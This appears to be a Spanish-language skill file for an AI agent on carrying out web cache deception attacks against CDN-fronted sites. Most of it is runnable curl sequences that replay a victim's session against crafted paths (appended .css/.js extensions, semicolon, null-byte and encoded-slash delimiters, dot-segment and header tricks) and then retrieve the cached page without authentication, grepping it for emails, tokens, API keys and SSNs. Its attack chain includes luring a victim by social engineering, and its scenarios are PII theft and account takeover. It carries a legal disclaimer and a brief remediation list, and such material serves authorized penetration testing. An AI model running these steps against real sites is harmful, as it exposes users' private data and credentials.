---
name: performing-web-cache-deception-attack
description: Ejecuta ataques de engaño de caché web explotando discrepancias de normalización
  de rutas entre capas de caché de CDN/proxy inverso (Cloudflare, Akamai, Varnish,
  Nginx) y servidores de origen para almacenar en caché y recuperar contenido autenticado
  sensible. Usar al probar aplicaciones detrás de CDNs por configuraciones erróneas
  de clave de caché, durante caza de bug bounty en sitios con caché agresivo, o al
  evaluar la exposición de datos sensibles a través de configuraciones erróneas de
  la capa de caché.
domain: cybersecurity
subdomain: web-application-security
tags:
- web-cache-deception
- cdn-attack
- cache-poisoning
- path-normalization
- cloudflare
- cache-key
- static-resource
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1078.004
---

# Realizar Ataque de Engaño de Caché Web

## Cuándo Usar
- Al probar aplicaciones detrás de CDNs o proxies inversos (Cloudflare, Akamai, Varnish, Nginx)
- Durante la evaluación del comportamiento de almacenamiento en caché de páginas autenticadas
- Al evaluar diferencias de normalización de rutas entre las capas de caché y de origen
- Durante actividades de bug bounty en aplicaciones con políticas de caché agresivas
- Al probar la exposición de datos sensibles por configuraciones erróneas de la capa de caché

## Requisitos Previos
- Comprensión de los mecanismos de caché HTTP (encabezados Cache-Control, Vary, Age)
- Conocimiento de la normalización de rutas de CDN y la construcción de claves de caché
- Burp Suite para interceptar y construir solicitudes
- Dos sesiones de navegador (víctima autenticada y atacante no autenticado)
- Comprensión de las diferencias de análisis de rutas URL entre tecnologías
- Familiaridad con plataformas CDN comunes (Cloudflare, Akamai, Fastly, AWS CloudFront)


> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas y fines educativos únicamente. Su uso no autorizado contra sistemas que no posee o para los que no tenga permiso escrito de prueba es ilegal y puede violar leyes sobre fraude informático.

## Flujo de Trabajo

### Paso 1 — Identificar la Capa de Caché y su Comportamiento
```bash
# Determine if a caching layer exists
curl -I http://target.com/account/profile
# Look for: X-Cache, CF-Cache-Status, Age, Via, X-Varnish headers

# Check caching rules for static extensions
curl -I "http://target.com/static/style.css"
# Look for: X-Cache: HIT, CF-Cache-Status: HIT, Age: >0

# Identify which extensions are cached
for ext in css js png jpg gif svg ico woff woff2 pdf; do
  echo -n "$ext: "
  curl -sI "http://target.com/test.$ext" | grep -i "x-cache\|cf-cache"
done
```

### Paso 2 — Probar Engaño de Caché Basado en Rutas
```bash
# Classic web cache deception: append static extension to dynamic URL
# Victim visits: http://target.com/account/profile/nonexistent.css
# If origin returns profile page and CDN caches it based on .css extension:

# Step 1: As victim (authenticated), visit:
curl -b "session=VICTIM_SESSION" "http://target.com/account/profile/anything.css"

# Step 2: As attacker (unauthenticated), request same URL:
curl "http://target.com/account/profile/anything.css"
# If victim's profile data is returned, cache deception is confirmed

# Test various extensions
for ext in css js png jpg svg ico woff2; do
  curl -b "session=VICTIM_SESSION" "http://target.com/account/profile/x.$ext" -o /dev/null
  sleep 2
  echo -n "$ext: "
  curl -s "http://target.com/account/profile/x.$ext" | head -c 200
  echo
done
```

### Paso 3 — Explotar Discrepancias Basadas en Delimitadores
```bash
# Use path delimiters that CDN and origin interpret differently
# Semicolon delimiter (ignored by CDN, processed by origin)
curl -b "session=VICTIM" "http://target.com/account/profile;anything.css"

# Encoded characters
curl -b "session=VICTIM" "http://target.com/account/profile%2Fstatic.css"
curl -b "session=VICTIM" "http://target.com/account/profile%3Bstyle.css"

# Null byte injection
curl -b "session=VICTIM" "http://target.com/account/profile%00.css"

# Fragment identifier abuse
curl -b "session=VICTIM" "http://target.com/account/profile%23.css"

# Dot segment normalization
curl -b "session=VICTIM" "http://target.com/static/..%2Faccount/profile"
```

### Paso 4 — Probar Discrepancias de Normalización
```bash
# Path traversal normalization differences
# CDN normalizes: /account/profile/../static/x.css -> /static/x.css (cached)
# Origin sees: /account/profile (dynamic page returned)

curl -b "session=VICTIM" "http://target.com/static/../account/profile"
# CDN may cache as /account/profile if it normalizes differently than origin

# Encoded path traversal
curl -b "session=VICTIM" "http://target.com/static/..%2faccount/profile"

# Case sensitivity differences
curl -b "session=VICTIM" "http://target.com/account/profile/X.CSS"

# Double-encoded paths
curl -b "session=VICTIM" "http://target.com/account/profile/%252e%252e/static.css"
```

### Paso 5 — Explotar la Manipulación de la Clave de Caché
```bash
# Identify cache key components
# CDN may use: scheme + host + path (excluding query string)
# Test if query string affects caching

curl -b "session=VICTIM" "http://target.com/account/profile?cachebuster=123.css"

# Test if the CDN uses the full path or normalized path as cache key
curl -b "session=VICTIM" "http://target.com/account/profile/./style.css"
curl "http://target.com/account/profile/./style.css"  # Check if cached

# Header-based cache key manipulation
curl -b "session=VICTIM" -H "X-Original-URL: /account/profile" \
  "http://target.com/static/cached.css"
```

### Paso 6 — Verificar y Documentar el Ataque
```bash
# Full attack chain:
# 1. Craft malicious URL: http://target.com/account/profile/x.css
# 2. Send URL to victim (via social engineering, email, etc.)
# 3. Victim clicks link while authenticated
# 4. CDN caches the authenticated response
# 5. Attacker requests the same URL without authentication
# 6. CDN serves cached authenticated content to attacker

# Verify cache status
curl -I "http://target.com/account/profile/x.css"
# Confirm: X-Cache: HIT or CF-Cache-Status: HIT

# Check what sensitive data is exposed
curl -s "http://target.com/account/profile/x.css" | grep -i "email\|name\|token\|api_key\|ssn"
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| Engaño de Caché | Engañar a la CDN para almacenar contenido dinámico autenticado como recurso estático |
| Normalización de Rutas | Cómo la CDN y el origen resuelven de forma diferente segmentos de ruta (../, ;, caracteres codificados) |
| Clave de Caché | Identificador que usa la CDN para almacenar/recuperar respuestas en caché (normalmente la ruta URL) |
| Truco de Extensión Estática | Agregar .css/.js/.png a URLs dinámicas para activar el comportamiento de caché |
| Discrepancia de Delimitadores | Caracteres (;, ?, #) interpretados de forma diferente por la caché frente al servidor de origen |
| Envenenamiento vs Engaño de Caché | El envenenamiento modifica la caché para todos los usuarios; el engaño almacena datos de una víctima específica |
| Encabezado Vary | Encabezado HTTP que controla qué atributos de la solicitud afectan la clave de caché |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Burp Suite | Proxy HTTP para construir solicitudes de engaño de caché |
| curl | Pruebas por línea de comandos del comportamiento de caché y encabezados de respuesta |
| Web Cache Vulnerability Scanner | Herramienta automatizada para detectar engaño/envenenamiento de caché |
| Param Miner | Extensión de Burp para descubrir parámetros de caché sin clave |
| Cloudflare Diagnostics | Análisis de encabezados CF-Cache-Status y cf-ray |
| Varnish CLI | Inspección directa de caché para configuraciones basadas en Varnish |

## Escenarios Comunes

1. **Robo de Datos de Perfil** — Almacenar en caché páginas autenticadas de perfil de usuario con PII (correo, dirección, teléfono) agregando la extensión .css a las URLs de perfil
2. **Exposición de Tokens de API** — Almacenar en caché páginas del panel de API que muestran tokens y secretos mediante manipulación de rutas en la CDN
3. **Toma de Control de Cuentas** — Almacenar en caché páginas que contienen tokens de sesión o tokens CSRF, y luego usar los tokens robados para apropiarse de la cuenta
4. **Exposición de Datos Financieros** — Almacenar en caché páginas bancarias o de pago que muestran saldos de cuentas e historial de transacciones
5. **Caché del Panel de Administración** — Almacenar en caché páginas de administración accesibles mediante confusión de rutas basada en delimitadores en la CDN

## Formato de Salida

```
## Web Cache Deception Report
- **Target**: http://target.com
- **CDN**: Cloudflare
- **Vulnerability**: Path-based cache deception via static extension appending

### Cache Behavior Analysis
| Extension | Cached | Cache-Control | TTL |
|-----------|--------|---------------|-----|
| .css | Yes | public, max-age=86400 | 24h |
| .js | Yes | public, max-age=86400 | 24h |
| .png | Yes | public, max-age=604800 | 7d |

### Exploitation Results
| Victim URL | Cached Data | Sensitive Fields |
|-----------|-------------|-----------------|
| /account/profile/x.css | Full profile page | Email, Name, API Key |
| /account/settings/x.js | Settings page | 2FA backup codes |

### Remediation
- Configure CDN to respect Cache-Control: no-store on dynamic pages
- Implement Vary: Cookie header on authenticated endpoints
- Use path-based routing rules that reject unexpected extensions
- Enable consistent path normalization between CDN and origin
```
